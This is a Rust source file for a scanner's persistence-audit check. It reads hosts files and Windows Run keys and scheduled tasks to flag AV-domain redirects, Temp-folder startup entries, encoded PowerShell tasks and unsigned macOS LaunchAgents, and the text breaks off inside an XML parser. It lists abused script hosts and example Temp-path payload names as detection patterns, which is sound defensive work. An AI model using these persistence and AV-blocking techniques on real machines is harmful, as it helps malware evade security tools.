//! Cross-platform persistence, scheduled task, hosts-file, and macOS
//! LaunchAgent/CodeSign audit check (`ADR-026`).
//!
//! Inspired by Sysinternals Autoruns (Windows) and Objective-See KnockKnock
//! (macOS), this check detects high-signal persistence and security-control
//! tampering without invoking a shell:
//!
//! 1. **Hosts-file security-vendor loopback redirect (all OSes):** bounded,
//!    symlink-safe read of `/etc/hosts` or `%SystemRoot%\System32\drivers\etc\hosts`
//!    detecting antivirus, security, or OS update domains mapped to loopback or
//!    unspecified addresses (`127.0.0.1`, `0.0.0.0`, `::1`, `::`). Emits
//!    `hosts:security_vendor_loopback_redirect`.
//! 2. **Windows Temp-Run persistence, encoded PowerShell Scheduled Tasks, and
//!    Defender / SmartScreen / Firewall tampering:** pure cross-platform
//!    parsers/analyzers paired with Windows-only read-only native acquisition
//!    (`winreg`, `windows-service`, and absolute-path `schtasks.exe` argv-only
//!    query). Emits:
//!    - `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\AppData\Local\Temp`
//!    - `schtask:powershell:-encodedcommand`
//!    - `service:WinDefend:disabled`
//!    - `security:smartscreen_or_firewall_disabled`
//! 3. **macOS LaunchAgent / LaunchDaemon spoofed `com.apple.*` label & unsigned
//!    binary audit:** pure `quick-xml` plist parser + `codesign` output parser
//!    paired with macOS-only read-only `/usr/bin/codesign --verify --strict`
//!    (argv-only, zero shell). Emits `macos:unsigned_launchagent_detected`.
//! 4. **Remediation vs. AV/EDR escalation boundary:** active malware and
//!    security-control tampering findings are tagged `escalation: av_edr_required`
//!    (escalate to Defender repair / Defender Offline Scan / dedicated AV; never
//!    silently auto-clean), while annoyware/PUP persistence anchors are tagged
//!    `escalation: reversible_quarantine` (eligible for disable-before-delete
//!    quarantine after user consent).

use crate::scanner::Issue;
use crate::scanner::checks::CheckOutcome;
use crate::scanner::checks::startup_items_windows::extract_target_path;
use crate::scanner::indicator_registry::{
  INDICATOR_HKCU_RUN_TEMP, INDICATOR_HOSTS_SECURITY_VENDOR_LOOPBACK,
  INDICATOR_MACOS_UNSIGNED_LAUNCHAGENT, INDICATOR_SCHTASK_ENCODED_POWERSHELL,
  INDICATOR_SMARTSCREEN_OR_FIREWALL_DISABLED, INDICATOR_WINDEFEND_DISABLED,
  PERSISTENCE_PRODUCED_INDICATORS, RemediationDisposition,
};
use quick_xml::Reader;
use quick_xml::events::Event;
use serde::{Deserialize, Serialize};
use std::collections::HashSet;
use std::fs::File;
use std::io::Read;
use std::net::IpAddr;
use std::path::{Path, PathBuf};
use std::str::FromStr;
use tracing::{debug, warn};

/// Check name registered in [`crate::scanner::engine::ScanEngine`].
pub const CHECK_NAME: &str = "persistence_audit";

/// Canonical signature-pack indicator patterns produced by this module.
///
/// Verified against `fixtures/signature-packs/malware-persistence-indicators.json`
/// by the signature-pack parity test in [`crate::scanner::indicator_registry`].
pub const PRODUCED_INDICATORS: &[&str] = PERSISTENCE_PRODUCED_INDICATORS;

/// Prefix written to `Issue.evidence` carrying the structured remediation
/// disposition (`"escalation: av_edr_required"` or
/// `"escalation: reversible_quarantine"`).
pub const ESCALATION_EVIDENCE_PREFIX: &str = "escalation: ";

/// Default maximum byte length read from the OS `hosts` file (2 MiB).
pub const DEFAULT_MAX_HOSTS_BYTES: usize = 2 * 1024 * 1024;
/// Minimum permitted `max_hosts_bytes` ceiling (4 KiB).
pub const MIN_HOSTS_BYTES: usize = 4096;
/// Maximum permitted `max_hosts_bytes` ceiling (8 MiB).
pub const MAX_HOSTS_BYTES: usize = 8 * 1024 * 1024;

/// Default maximum byte length read from a single macOS `.plist` file (512 KiB).
pub const DEFAULT_MAX_PLIST_BYTES: usize = 512 * 1024;
/// Minimum permitted `max_plist_bytes` ceiling (4 KiB).
pub const MIN_PLIST_BYTES: usize = 4096;
/// Maximum permitted `max_plist_bytes` ceiling (2 MiB).
pub const MAX_PLIST_BYTES: usize = 2 * 1024 * 1024;

/// Default maximum `.plist` files inspected per macOS Launch directory.
pub const DEFAULT_MAX_PLISTS_PER_DIR: usize = 512;
/// Default maximum Windows Scheduled Tasks parsed from a single query.
pub const DEFAULT_MAX_SCHTASKS: usize = 512;
/// Default maximum bytes read from `schtasks.exe` stdout (4 MiB).
pub const DEFAULT_MAX_SCHTASKS_STDOUT_BYTES: usize = 4 * 1024 * 1024;
/// Minimum permitted `max_schtasks_stdout_bytes` ceiling (64 KiB).
pub const MIN_SCHTASKS_STDOUT_BYTES: usize = 64 * 1024;
/// Maximum permitted `max_schtasks_stdout_bytes` ceiling (16 MiB).
pub const MAX_SCHTASKS_STDOUT_BYTES: usize = 16 * 1024 * 1024;
/// Default timeout in seconds for read-only `schtasks.exe` enumeration.
pub const DEFAULT_SCHTASKS_TIMEOUT_SECS: u64 = 15;
/// Maximum wall-clock duration permitted for a single `/usr/bin/codesign`
/// invocation on macOS before failing closed.
pub const CODESIGN_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(5);
/// Maximum stdout/stderr bytes buffered from a single bounded helper command.
#[cfg(target_os = "macos")]
const CODESIGN_MAX_OUTPUT_BYTES: usize = 256 * 1024;
/// Default maximum detail lines attached to a single emitted [`Issue`].
pub const DEFAULT_MAX_EVIDENCE_ITEMS: usize = 16;

/// Win32 Service Control Manager `Start` registry value indicating a disabled
/// service (`SERVICE_DISABLED`).
pub const WIN32_SERVICE_DISABLED: u32 = 4;

/// Curated security, antivirus, EDR, and OS update vendor base domains
/// (DNS label-boundary suffix matched) that active malware commonly hijacks in
/// `/etc/hosts` or `%SystemRoot%\System32\drivers\etc\hosts` to block signature
/// updates and remediation tools.
///
/// Deliberately excludes bare `microsoft.com` so common privacy hosts lists
/// blocking telemetry hosts (such as `vortex.data.microsoft.com` or
/// `watson.telemetry.microsoft.com`) never trigger false-positive malware alerts;
/// only specific Microsoft update and security hostnames are listed.
pub const SECURITY_VENDOR_DOMAINS: &[&str] = &[
  "windowsupdate.com",
  "update.microsoft.com",
  "download.windowsupdate.com",
  "wdcp.microsoft.com",
  "definitionupdates.microsoft.com",
  "security.microsoft.com",
  "defender.microsoft.com",
  "malwarebytes.com",
  "virustotal.com",
  "kaspersky.com",
  "bitdefender.com",
  "norton.com",
  "mcafee.com",
  "avast.com",
  "avg.com",
  "eset.com",
  "eset.eu",
  "crowdstrike.com",
  "sentinelone.com",
  "sophos.com",
  "trendmicro.com",
  "webroot.com",
  "f-secure.com",
  "clamav.net",
];

/// Exact-match security service hostnames (matched verbatim rather than via
/// wildcard subdomain suffix so local developer subdomains such as
/// `dev.justfixit.ai` never false-positive).
pub const EXACT_SECURITY_VENDOR_HOSTS: &[&str] =
  &["justfixit.ai", "updates.justfixit.ai", "api.justfixit.ai"];

/// Subdomain labels commonly used by adblock/privacy hosts lists (mapped to
/// `0.0.0.0` or `::`) that must not be misclassified as malware blocking AV/OS
/// security updates.
const AD_TELEMETRY_HOST_LABELS: &[&str] = &[
  "telemetry",
  "metrics",
  "ads",
  "adservice",
  "analytics",
  "tracking",
  "tracker",
  "beacon",
  "pixel",
  "stats",
  "crashlytics",
];

/// Returns `true` when `hostname` is an ad/telemetry subdomain of
/// `matched_vendor` mapped to an unspecified sinkhole IP (`0.0.0.0` or `::`).
fn is_ad_or_telemetry_sinkhole_host(hostname: &str, matched_vendor: &str, ip: IpAddr) -> bool {
  if !ip.is_unspecified() {
    return false;
  }
  let Some(prefix) = hostname
    .strip_suffix(matched_vendor)
    .and_then(|p| p.strip_suffix('.'))
  else {
    return false;
  };
  prefix.split('.').any(|label| {
    AD_TELEMETRY_HOST_LABELS.contains(&label)
      || label.starts_with("telemetry-")
      || label.starts_with("metrics-")
      || label.starts_with("analytics-")
      || label.starts_with("adservice-")
  })
}

/// Validated configuration bounds for [`PersistenceAuditConfig`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PersistenceAuditConfig {
  /// Maximum bytes read from the OS `hosts` file.
  pub max_hosts_bytes: usize,
  /// Maximum bytes read from a single macOS `.plist` file.
  pub max_plist_bytes: usize,
  /// Maximum `.plist` entries inspected per LaunchAgent/LaunchDaemon directory.
  pub max_plists_per_dir: usize,
  /// Maximum Windows Scheduled Tasks retained during CSV parsing.
  pub max_schtasks: usize,
  /// Maximum bytes read from `schtasks.exe` stdout on Windows.
  pub max_schtasks_stdout_bytes: usize,
  /// Maximum wall-clock seconds to wait for `schtasks.exe` before terminating.
  pub schtasks_timeout_secs: u64,
  /// Maximum detail lines included in each emitted [`Issue::evidence`].
  pub max_evidence_items: usize,
}

impl Default for PersistenceAuditConfig {
  fn default() -> Self {
    Self {
      max_hosts_bytes: DEFAULT_MAX_HOSTS_BYTES,
      max_plist_bytes: DEFAULT_MAX_PLIST_BYTES,
      max_plists_per_dir: DEFAULT_MAX_PLISTS_PER_DIR,
      max_schtasks: DEFAULT_MAX_SCHTASKS,
      max_schtasks_stdout_bytes: DEFAULT_MAX_SCHTASKS_STDOUT_BYTES,
      schtasks_timeout_secs: DEFAULT_SCHTASKS_TIMEOUT_SECS,
      max_evidence_items: DEFAULT_MAX_EVIDENCE_ITEMS,
    }
  }
}

impl PersistenceAuditConfig {
  /// Validate all resource bounds fail-closed before scanning.
  ///
  /// # Errors
  /// Returns an error string if any configured limit is zero or outside its
  /// allowed safety range.
  pub fn validate(&self) -> Result<(), String> {
    if self.max_hosts_bytes < MIN_HOSTS_BYTES || self.max_hosts_bytes > MAX_HOSTS_BYTES {
      return Err(format!(
        "max_hosts_bytes {} out of allowed range [{MIN_HOSTS_BYTES}, {MAX_HOSTS_BYTES}]",
        self.max_hosts_bytes
      ));
    }
    if self.max_plist_bytes < MIN_PLIST_BYTES || self.max_plist_bytes > MAX_PLIST_BYTES {
      return Err(format!(
        "max_plist_bytes {} out of allowed range [{MIN_PLIST_BYTES}, {MAX_PLIST_BYTES}]",
        self.max_plist_bytes
      ));
    }
    if self.max_plists_per_dir == 0 || self.max_plists_per_dir > 4096 {
      return Err(format!(
        "max_plists_per_dir {} out of allowed range [1, 4096]",
        self.max_plists_per_dir
      ));
    }
    if self.max_schtasks == 0 || self.max_schtasks > 4096 {
      return Err(format!(
        "max_schtasks {} out of allowed range [1, 4096]",
        self.max_schtasks
      ));
    }
    if self.max_schtasks_stdout_bytes < MIN_SCHTASKS_STDOUT_BYTES
      || self.max_schtasks_stdout_bytes > MAX_SCHTASKS_STDOUT_BYTES
    {
      return Err(format!(
        "max_schtasks_stdout_bytes {} out of allowed range [{MIN_SCHTASKS_STDOUT_BYTES}, {MAX_SCHTASKS_STDOUT_BYTES}]",
        self.max_schtasks_stdout_bytes
      ));
    }
    if self.schtasks_timeout_secs == 0 || self.schtasks_timeout_secs > 60 {
      return Err(format!(
        "schtasks_timeout_secs {} out of allowed range [1, 60]",
        self.schtasks_timeout_secs
      ));
    }
    if self.max_evidence_items == 0 || self.max_evidence_items > 128 {
      return Err(format!(
        "max_evidence_items {} out of allowed range [1, 128]",
        self.max_evidence_items
      ));
    }
    Ok(())
  }
}

/// Structured persistence or security-control finding emitted by the pure
/// analyzers before conversion into a scanner [`Issue`].
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PersistenceFinding {
  /// Stable deterministic issue identifier.
  pub id: String,
  /// Short user-facing summary title.
  pub title: String,
  /// Detailed description including remediation vs. AV/EDR guidance.
  pub description: String,
  /// Scanner severity (`0` = critical, `1` = warning, `2` = info).
  pub severity: u8,
  /// Issue category (`"malware"` or `"startup"`).
  pub category: String,
  /// Canonical signature-pack indicator pattern (empty only for supplementary
  /// non-pack annoyware findings).
  pub indicator: Option<String>,
  /// Remediation vs. AV/EDR escalation boundary (`av_edr_required` vs.
  /// `reversible_quarantine`).
  pub escalation: RemediationDisposition,
  /// Recommended verified JFX remediation or escalation package ID, if any.
  pub fix_package_id: Option<String>,
  /// Bounded supporting evidence details.
  pub details: Vec<String>,
}

impl PersistenceFinding {
  /// Convert this structured finding into a [`crate::scanner::Issue`] whose
  /// `evidence` begins with the canonical indicator (when present) and the
  /// structured `escalation: <disposition>` marker so both
  /// [`crate::scanner::signature_eval`] and downstream UI/repair gates can
  /// consume it deterministically.
  pub fn to_issue(&self, max_evidence_items: usize) -> Issue {
    let mut evidence = Vec::new();
    if let Some(ind) = &self.indicator {
      if !ind.trim().is_empty() {
        evidence.push(ind.clone());
      }
    }
    evidence.push(format!(
      "{ESCALATION_EVIDENCE_PREFIX}{}",
      self.escalation.as_str()
    ));
    evidence.extend(self.details.iter().take(max_evidence_items).cloned());

    Issue {
      id: self.id.clone(),
      title: self.title.clone(),
      description: self.description.clone(),
      severity: self.severity,
      category: self.category.clone(),
      fix_package_id: self.fix_package_id.clone(),
      evidence,
      local_details: Vec::new(),
    }
  }
}

/// Returns `true` if `issue` carries the `escalation: av_edr_required` tag,
/// indicating active malware or security-control tampering that must NEVER be
/// silently auto-cleaned.
pub fn issue_requires_av_edr_escalation(issue: &Issue) -> bool {
  let expected = format!(
    "{ESCALATION_EVIDENCE_PREFIX}{}",
    RemediationDisposition::AvEdrRequired.as_str()
  );
  issue.evidence.iter().any(|ev| ev.trim() == expected)
}

// ---------------------------------------------------------------------------
// Symlink-safe bounded file reader
// ---------------------------------------------------------------------------

/// Read a regular UTF-8 (or lossy UTF-8) file safely without following
/// symlinks, reparse points, FIFOs, or sockets, enforcing a strict byte cap
/// against OOM and TOCTOU growth.
///
/// # Errors
/// Returns an error if the path does not exist, is a symlink/reparse point or
/// non-regular file, fails inode verification on Unix, or exceeds `max_bytes`.
pub fn read_regular_file_bounded(path: &Path, max_bytes: usize) -> Result<String, String> {
  if max_bytes == 0 {
    return Err("max_bytes must be greater than zero".into());
  }

  let meta = std::fs::symlink_metadata(path)
    .map_err(|err| format!("failed to stat {}: {err}", path.display()))?;

  // Reject symlinks, directories, FIFOs, sockets, and device nodes up front.
  if !meta.file_type().is_file() {
    return Err(format!(
      "refusing to read non-regular or symlinked path {}",
      path.display()
    ));
  }

  #[cfg(windows)]
  {
    use std::os::windows::fs::MetadataExt;
    const FILE_ATTRIBUTE_REPARSE_POINT: u32 = 0x0400;
    if meta.file_attributes() & FILE_ATTRIBUTE_REPARSE_POINT != 0 {
      return Err(format!(
        "refusing to read Windows reparse point {}",
        path.display()
      ));
    }
  }

  if meta.len() > max_bytes as u64 {
    return Err(format!(
      "{} size ({} bytes) exceeds maximum cap ({max_bytes} bytes)",
      path.display(),
      meta.len()
    ));
  }

  let file = File::open(path).map_err(|err| format!("failed to open {}: {err}", path.display()))?;

  // Verify open file descriptor matches pre-open regular file metadata to
  // close TOCTOU symlink-swap windows without requiring unsafe FFI.
  #[cfg(unix)]
  {
    use std::os::unix::fs::MetadataExt;
    let fd_meta = file
      .metadata()
      .map_err(|err| format!("failed to fstat {}: {err}", path.display()))?;
    if !fd_meta.file_type().is_file() || fd_meta.dev() != meta.dev() || fd_meta.ino() != meta.ino()
    {
      return Err(format!(
        "refusing to read {}: file identity changed during open (possible symlink swap)",
        path.display()
      ));
    }
  }

  let mut buf = Vec::new();
  let cap = (max_bytes as u64).saturating_add(1);
  file
    .take(cap)
    .read_to_end(&mut buf)
    .map_err(|err| format!("failed to read {}: {err}", path.display()))?;

  if buf.len() > max_bytes {
    return Err(format!(
      "{} exceeded maximum read cap ({max_bytes} bytes)",
      path.display()
    ));
  }

  let text = String::from_utf8_lossy(&buf);
  Ok(text.strip_prefix('\u{feff}').unwrap_or(&text).to_string())
}

// ---------------------------------------------------------------------------
// 1. Hosts-file security-vendor loopback redirect audit (all OSes)
// ---------------------------------------------------------------------------

/// A single suspicious `hosts` entry redirecting a known security or OS update
/// vendor domain to a loopback or unspecified IP address.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HostsRedirectHit {
  /// Loopback or unspecified target address (`127.0.0.1`, `0.0.0.0`, `::1`, `::`).
  pub ip: String,
  /// Normalized lowercase hostname found in the `hosts` file.
  pub hostname: String,
  /// Matched canonical security vendor base domain.
  pub matched_vendor: String,
}

/// Returns `true` when `hostname` equals `vendor` or is a strict DNS subdomain
/// of `vendor` (label-boundary safe: rejects `notmicrosoft.com` and
/// `microsoft.com.attacker.test`).
pub fn domain_matches_security_vendor(hostname: &str, vendor: &str) -> bool {
  let host = hostname.trim().trim_end_matches('.').to_ascii_lowercase();
  let vend = vendor.trim().trim_end_matches('.').to_ascii_lowercase();
  if host.is_empty() || vend.is_empty() {
    return false;
  }
  if host == vend {
    return true;
  }
  host
    .strip_suffix(&vend)
    .is_some_and(|prefix| prefix.ends_with('.'))
}

/// Parse OS `hosts` file text and return every non-comment entry mapping a
/// known security/antivirus/update vendor domain to a loopback (`127.0.0.0/8`,
/// `::1`) or unspecified (`0.0.0.0`, `::`) address.
pub fn parse_hosts_security_redirects(content: &str) -> Vec<HostsRedirectHit> {
  let mut hits = Vec::new();
  let mut seen = HashSet::new();

  for raw_line in content.lines() {
    let without_bom = raw_line.trim_start_matches('\u{feff}');
    let active = without_bom.split('#').next().unwrap_or("").trim();
    if active.is_empty() {
      continue;
    }

    let mut tokens = active.split_whitespace();
    let Some(ip_raw) = tokens.next() else {
      continue;
    };

    // Strip optional IPv6 zone identifier (e.g. `::1%lo0`) before parsing.
    let ip_clean = ip_raw.split('%').next().unwrap_or(ip_raw);
    let Ok(ip_addr) = IpAddr::from_str(ip_clean) else {
      continue;
    };
    if !ip_addr.is_loopback() && !ip_addr.is_unspecified() {
      continue;
    }

    for host_raw in tokens {
      let normalized = host_raw.trim().trim_end_matches('.').to_ascii_lowercase();
      if normalized.is_empty() {
        continue;
      }
      let matched_vendor = EXACT_SECURITY_VENDOR_HOSTS
        .iter()
        .copied()
        .find(|&exact| normalized == exact)
        .or_else(|| {
          SECURITY_VENDOR_DOMAINS
            .iter()
            .copied()
            .find(|&v| domain_matches_security_vendor(&normalized, v))
        });

      if let Some(vendor) = matched_vendor {
        if is_ad_or_telemetry_sinkhole_host(&normalized, vendor, ip_addr) {
          continue;
        }
        let dedup_key = format!("{ip_addr}->{normalized}");
        if seen.insert(dedup_key) {
          hits.push(HostsRedirectHit {
            ip: ip_addr.to_string(),
            hostname: normalized,
            matched_vendor: vendor.to_string(),
          });
        }
      }
    }
  }

  // Exempt solo `api.justfixit.ai` local development/routing entries when no
  // other security/AV/update vendor domains are hijacked in the hosts file.
  if !hits.is_empty() && hits.iter().all(|h| h.hostname == "api.justfixit.ai") {
    hits.clear();
  }

  hits
}

/// Convert parsed [`HostsRedirectHit`] records into a [`PersistenceFinding`]
/// emitting `hosts:security_vendor_loopback_redirect` with
/// `RemediationDisposition::AvEdrRequired`.
pub fn analyze_hosts_redirects(
  hits: &[HostsRedirectHit],
  config: &PersistenceAuditConfig,
) -> Option<PersistenceFinding> {
  if hits.is_empty() {
    return None;
  }

  let details: Vec<String> = hits
    .iter()
    .take(config.max_evidence_items)
    .map(|h| format!("{} -> {} (vendor: {})", h.hostname, h.ip, h.matched_vendor))
    .collect();

  Some(PersistenceFinding {
    id: "persistence-hosts-security-redirect".into(),
    title: "Hosts file redirects security or update domains to loopback".into(),
    description: format!(
      "Detected {} hosts-file entry(ies) redirecting antivirus, security, or OS update domains to a loopback/null address. This is a strong indicator of active malware blocking security tools; escalate to Defender Offline Scan or dedicated AV/EDR rather than silently auto-cleaning.",
      hits.len()
    ),
    severity: 0,
    category: "malware".into(),
    indicator: Some(INDICATOR_HOSTS_SECURITY_VENDOR_LOOPBACK.into()),
    escalation: RemediationDisposition::AvEdrRequired,
    fix_package_id: None,
    details,
  })
}

/// Read and analyze a `hosts` file at `path` using fail-closed bounded,
/// symlink-safe I/O.
pub fn audit_hosts_file_path(
  path: &Path,
  config: &PersistenceAuditConfig,
) -> Result<Option<PersistenceFinding>, String> {
  config.validate()?;
  let content = read_regular_file_bounded(path, config.max_hosts_bytes)?;
  let hits = parse_hosts_security_redirects(&content);
  Ok(analyze_hosts_redirects(&hits, config))
}

/// Resolve the canonical OS `hosts` file path for the current platform.
pub fn default_hosts_file_path() -> PathBuf {
  #[cfg(windows)]
  {
    let sys_root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".to_string());
    PathBuf::from(sys_root).join(r"System32\drivers\etc\hosts")
  }
  #[cfg(not(windows))]
  {
    PathBuf::from("/etc/hosts")
  }
}

// ---------------------------------------------------------------------------
// 2. Windows Temp-Run, Scheduled Task & Security-Control Audit (Pure + Native)
// ---------------------------------------------------------------------------

/// A single Windows Registry `Run` / `RunOnce` / `Policies\Explorer\Run`
/// persistence entry.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct WindowsRunEntry {
  /// Registry hive name (e.g. `"HKCU"`, `"HKLM"`).
  pub hive: String,
  /// Registry subkey path (e.g. `r"Software\Microsoft\Windows\CurrentVersion\Run"`).
  pub key_path: String,
  /// Registry value name.
  pub value_name: String,
  /// Raw command line stored in the registry value.
  pub command: String,
}

/// Returns `true` when a Windows Run command executes directly from, or passes
/// a payload located in, `AppData\Local\Temp`, `%TEMP%`, `%TMP%`, or
/// `\Windows\Temp\`.
pub fn is_windows_temp_run_command(command: &str) -> bool {
  let normalized = command.trim().replace('/', "\\").to_ascii_lowercase();
  if normalized.is_empty() {
    return false;
  }

  let target = extract_target_path(command)
    .replace('/', "\\")
    .to_ascii_lowercase();

  let has_temp_path = |s: &str| {
    s.contains(r"\appdata\local\temp\")
      || s.contains(r"%temp%\")
      || s.contains(r"%tmp%\")
      || s.contains(r"%localappdata%\temp\")
      || s.contains(r"\windows\temp\")
  };

  if has_temp_path(&target) {
    return true;
  }

  // Catch interpreter wrappers launching a payload from Temp (e.g.
  // `wscript.exe "C:\Users\alice\AppData\Local\Temp\stage.vbs"` or
  // `C:\Windows\System32\wscript.exe "%TEMP%\loader.vbs"`).
  let target_base = target.rsplit('\\').next().unwrap_or(&target);
  let target_stem = target_base.strip_suffix(".exe").unwrap_or(target_base);
  let is_script_host = matches!(
    target_stem,
    "powershell" | "pwsh" | "cmd" | "wscript" | "cscript" | "mshta" | "rundll32" | "regsvr32"
  );

  is_script_host && has_temp_path(&normalized)
}

/// Returns `true` when `key_path` targets a `RunOnce` key, which legitimate
/// Windows installers routinely use for post-reboot cleanup in `%TEMP%`.
fn is_run_once_key_path(key_path: &str) -> bool {
  let normalized = key_path.trim().replace('/', "\\");
  normalized
    .rsplit('\\')
    .next()
    .is_some_and(|leaf| leaf.eq_ignore_ascii_case("runonce"))
}

/// Analyze Windows Registry `Run` entries (excluding `RunOnce`, which
/// legitimate installers use for post-reboot temp cleanup) for persistence
/// pointing into `AppData\Local\Temp` or `%TEMP%`, emitting
/// `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\AppData\Local\Temp`
/// with `RemediationDisposition::AvEdrRequired`.
pub fn analyze_windows_temp_run_entries(
  entries: &[WindowsRunEntry],
  config: &PersistenceAuditConfig,
) -> Option<PersistenceFinding> {
  let suspicious: Vec<&WindowsRunEntry> = entries
    .iter()
    .filter(|e| !is_run_once_key_path(&e.key_path) && is_windows_temp_run_command(&e.command))
    .collect();

  if suspicious.is_empty() {
    return None;
  }

  let details: Vec<String> = suspicious
    .iter()
    .take(config.max_evidence_items)
    .map(|e| {
      format!(
        r"{}\{}\{} = {}",
        e.hive, e.key_path, e.value_name, e.command
      )
    })
    .collect();

  Some(PersistenceFinding {
    id: "persistence-windows-hkcu-run-temp".into(),
    title: "Windows startup Run key executes from a temporary directory".into(),
    description: format!(
      "Detected {} Windows Run registry persistence entry(ies) launching from AppData\\Local\\Temp or %TEMP%. Malware droppers commonly persist from temporary folders; escalate to Defender or dedicated AV/EDR rather than silently auto-cleaning.",
      suspicious.len()
    ),
    severity: 0,
    category: "malware".into(),
    indicator: Some(INDICATOR_HKCU_RUN_TEMP.into()),
    escalation: RemediationDisposition::AvEdrRequired,
    fix_package_id: Some("com.justfixit.partner.malwarebytes.install-ready".into()),
    details,
  })
}

/// A single Windows Scheduled Task entry parsed from `schtasks /query /fo CSV /v`
/// or Task Scheduler XML.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ScheduledTaskEntry {
  /// Full scheduled task path/name (e.g. `\Microsoft\Windows\...` or `\Updater`).
  pub task_name: String,
  /// Task status (`"Ready"`, `"Running"`, `"Disabled"`, etc.).
  pub status: String,
  /// Command line executed by the task (`Task To Run` / `<Command>` + `<Arguments>`).
  pub task_to_run: String,
  /// Optional task author metadata.
  pub author: Option<String>,
}

/// Parse a single RFC-4180 CSV line supporting quoted fields and `""` escaped
/// double quotes.
fn parse_csv_record(line: &str) -> Vec<String> {
  let mut fields = Vec::new();
  let mut current = String::new();
  let mut in_quotes = false;
  let mut chars = line.chars().peekable();

  while let Some(ch) = chars.next() {
    if in_quotes {
      if ch == '"' {
        if chars.peek() == Some(&'"') {
          chars.next();
          current.push('"');
        } else {
          in_quotes = false;
        }
      } else {
        current.push(ch);
      }
    } else {
      match ch {
        '"' => in_quotes = true,
        ',' => {
          fields.push(current.trim().to_string());
          current.clear();
        }
        _ => current.push(ch),
      }
    }
  }
  fields.push(current.trim().to_string());
  fields
}

/// Parse bounded [`ScheduledTaskEntry`] records from `schtasks /query /fo CSV /v`
/// output.
///
/// Handles repeated header rows emitted by `schtasks.exe`, quoted fields
/// containing commas, and deduplicates identical `(task_name, task_to_run)`
/// tuples up to `max_tasks`.
pub fn parse_schtasks_csv(csv_text: &str, max_tasks: usize) -> Vec<ScheduledTaskEntry> {
  if max_tasks == 0 {
    return Vec::new();
  }

  let mut tasks = Vec::new();
  let mut seen = HashSet::new();
  let mut idx_name: Option<usize> = None;
  let mut idx_status: Option<usize> = None;
  let mut idx_run: Option<usize> = None;
  let mut idx_author: Option<usize> = None;

  for raw_line in csv_text.lines() {
    let line = raw_line.trim_start_matches('\u{feff}').trim();
    if line.is_empty() {
      continue;
    }

    let cols = parse_csv_record(line);
    if cols.is_empty() {
      continue;
    }

    // Detect initial or repeated CSV header rows.
    let name_col = cols
      .iter()
      .position(|c| c.eq_ignore_ascii_case("TaskName") || c.eq_ignore_ascii_case("Task Name"));
    let run_col = cols
      .iter()
      .position(|c| c.eq_ignore_ascii_case("Task To Run"));

    if let (Some(n), Some(r)) = (name_col, run_col) {
      idx_name = Some(n);
      idx_run = Some(r);
      idx_status = cols.iter().position(|c| c.eq_ignore_ascii_case("Status"));
      idx_author = cols.iter().position(|c| c.eq_ignore_ascii_case("Author"));
      continue;
    }

    let (Some(n_idx), Some(r_idx)) = (idx_name, idx_run) else {
      continue;
    };

    let task_name = cols.get(n_idx).cloned().unwrap_or_default();
    let task_to_run = cols.get(r_idx).cloned().unwrap_or_default();
    if task_name.is_empty() || task_to_run.is_empty() || task_to_run.eq_ignore_ascii_case("N/A") {
      continue;
    }

    let status = idx_status
      .and_then(|i| cols.get(i))
      .cloned()
      .unwrap_or_default();
    let author = idx_author
      .and_then(|i| cols.get(i))
      .filter(|a| !a.is_empty() && !a.eq_ignore_ascii_case("N/A"))
      .cloned();

    let key = format!("{task_name}\0{task_to_run}");
    if seen.insert(key) {
      tasks.push(ScheduledTaskEntry {
        task_name,
        status,
        task_to_run,
        author,
      });
      if tasks.len() >= max_tasks {
        break;
      }
    }
  }

  tasks
}

/// Parse a single Windows Task Scheduler XML definition (`<Task>...</Task>`)
/// using `quick-xml` into a [`ScheduledTaskEntry`].
///
/// # Errors
/// Returns an error if the XML is malformed.
pub fn parse_schtasks_xml(
  xml_text: &str,
  task_name: &str,
) -> Result<Option<ScheduledTaskEntry>, String> {
  let tasks = parse_schtasks_xml_internal(xml_text, Some(task_name), 1)?;
  Ok(tasks.into_iter().next())
}

/// Parse a `schtasks.exe /query /xml ONE` document (`<Tasks><Task>...</Task></Tasks>`)
/// or standalone `<Task>...</Task>` using `quick-xml` into bounded
/// [`ScheduledTaskEntry`] records.
///
/// Extracts each task's canonical path from `<RegistrationInfo><URI>` (falling
/// back to the preceding XML comment when `<URI>` is absent) and deduplicates
/// identical `(task_name, task_to_run)` pairs up to `max_tasks`.
///
/// # Errors
/// Returns an error if the XML is malformed.
pub fn parse_schtasks_xml_one(
  xml_text: &str,
  max_tasks: usize,
) -> Result<Vec<ScheduledTaskEntry>, String> {
  parse_schtasks_xml_internal(xml_text, None, max_tasks)
}

fn parse_schtasks_xml_internal(
  xml_text: &str,
  override_task_name: Option<&str>,
  max_tasks: usize,
) -> Result<Vec<ScheduledTaskEntry>, String> {
  if max_tasks == 0 {
    return Ok(Vec::new());
  }
  let trimmed = xml_text.trim_start_matches('\u{feff}').trim();
  if trimmed.is_empty() {
    return Ok(Vec::new());
  }

  let mut reader = Reader::from_str(trimmed);
  reader.config_mut().trim_text(true);

  let mut tasks = Vec::new();
  let mut seen = HashSet::new();
  let mut current_tag = String::new();
  let mut saw_xml_root = false;
  let mut in_tasks = false;
  let mut in_task = false;
  let mut in_exec = false;
  let mut in_settings = false;
  let mut in_reg_info = false;
  let mut command = String::new();
  let mut arguments = String::new();
  let mut uri: Option<String> = None;
  let mut author: Option<String> = None;
  let mut enabled = true;
  let mut pending_comment_name: Option<String> = None;

  loop {
    match reader.read_event() {
      Ok(Event::Comment(e)) if !in_task => {
        let comment = String::from_utf8_lossy(e.as_ref()).trim().to_string();
        if !comment.is_empty() {
          pending_comment_name = Some(comment);
        }
      }
      Ok(Event::Start(e)) => {
        let tag = String::from_utf8_lossy(e.local_name().as_ref()).to_string();
        match tag.as_str() {
          "Tasks" => {
            saw_xml_root = true;
            in_tasks = true;
          }
          "Task" => {
            saw_xml_root = true;
            in_task = true;
            in_exec = false;
            in_settings = false;
            in_reg_info = false;
            command.clear();
            arguments.clear();
            uri = None;
            author = None;
            enabled = true;
          }
          "Exec" if in_task => {
            in_exec = true;
            command.clear();
            arguments.clear();
          }
          "Settings" if in_task => in_settings = true,
          "RegistrationInfo" if in_task => in_reg_info = true,
          _ => {}
        }
